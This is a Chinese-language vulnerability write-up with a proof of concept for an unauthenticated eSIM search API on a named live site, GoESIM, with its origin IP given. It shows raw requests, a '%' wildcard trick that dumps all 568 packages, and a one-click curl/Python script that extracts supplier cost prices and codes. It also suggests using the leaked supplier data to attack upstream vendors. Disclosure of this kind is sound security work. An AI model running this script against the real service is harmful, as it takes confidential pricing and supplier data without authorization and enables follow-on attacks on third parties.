# GoESIM 匿名商品搜索 → 供应商成本价泄露

## 1. 入口
GET https://<TARGET>/api/app/esim/destination/search
（用户端 app API，前端 H5/App 直接调用；实测源站 43.128.72.154:443，SNI/Host=www.goesim.org）

## 2. 最小复现请求（无任何凭据）
```
GET /api/app/esim/destination/search HTTP/1.1
Host: <TARGET>
User-Agent: Mozilla/5.0
Accept: */*

（不带 Authorization，不带 Cookie）
```
响应：
```
HTTP/1.1 200 OK
Content-Type: application/json

{"code":1000,"message":"success","data":[
  {"id":1,"code":"sg","name":"新加坡","packages":[
     {"packageCode":"P000021","name":"...","price":9.3,"costPrice":8.1,
      "currency":"USDT","supplier":"n6","n6ProductCode":"P000021",
      "priceLocked":true,"egressIpCountry":"...","syncedAt":"..."}
  ]},
  ...
]}
```
实测 body 417052 字节，md5 f0e445567ab18c2b0c8b3efcf0244869，19 个目的地 / 568 个套餐，568/568 含 costPrice。

## 3. 一次拉全（LIKE 通配）
keyword 直接进 LIKE 条件，传 % 或 _ 即命中全量：
```
GET /api/app/esim/destination/search?keyword=%25 HTTP/1.1
Host: <TARGET>
```
返回 200 / 417052B / md5 同上（与不带参数逐字节相同）。
`?keyword=日本` → 200 / 27793B，同样带 costPrice/supplier（说明过滤只在 keyword 上，字段裁剪没做）。

## 4. 一键脚本
```bash
#!/usr/bin/env bash
# 用法: ./goesim_costprice.sh https://www.goesim.org
B="${1:-https://www.goesim.org}"
curl -sk --noproxy '*' "$B/api/app/esim/destination/search" -o base.json \
     -w 'noparam: %{http_code} %{size_download}B\n'
curl -sk --noproxy '*' "$B/api/app/esim/destination/search?keyword=%25" -o all.json \
     -w 'wildcard: %{http_code} %{size_download}B\n'
python3 - <<'PY'
import json, hashlib
raw = open('all.json','rb').read()
print('md5', hashlib.md5(raw).hexdigest(), 'bytes', len(raw))
d = json.loads(raw)['data']
pk = [p for x in d for p in x.get('packages', [])]
has_cost = [p for p in pk if 'costPrice' in p]
print(f'destinations={len(d)} packages={len(pk)} with_costPrice={len(has_cost)}')
if has_cost:
    p = has_cost[0]
    print('sample:', {k: p.get(k) for k in
          ('packageCode','price','costPrice','currency','supplier','n6ProductCode','priceLocked')})
    bad = [p for p in has_cost if p['costPrice'] >= p['price']]
    print('costPrice>=price 条数(应为0):', len(bad))
PY
```

## 5. 判据
- 200 + `code:1000` + data 数组非空；
- 套餐对象含 `costPrice` / `supplier` / `n6ProductCode` / `priceLocked` / `syncedAt` / `egressIpCountry`；
- `costPrice < price` 恒成立（7.4<8.5, 8.1<9.3, 14.1<15.0）→ 是内部进价而非公开定价。

证伪条件：若 costPrice 恒等于 price，或 supplier 只是公开品牌名，则不成立。

## 6. 影响
- 全量进价与毛利结构（成本价 vs 零售价）；
- 上游供应商身份与商品编码（n6 / n6ProductCode），可用于供应链溯源与横向打上游；
- priceLocked 暴露平台的锁价策略。

## 7. 注意
- 必须 `--noproxy '*'` 或 raw TLS 直连真实网卡，本机 TUN/代理会返回假响应；
- 只读 GET，禁止触碰下单/支付接口。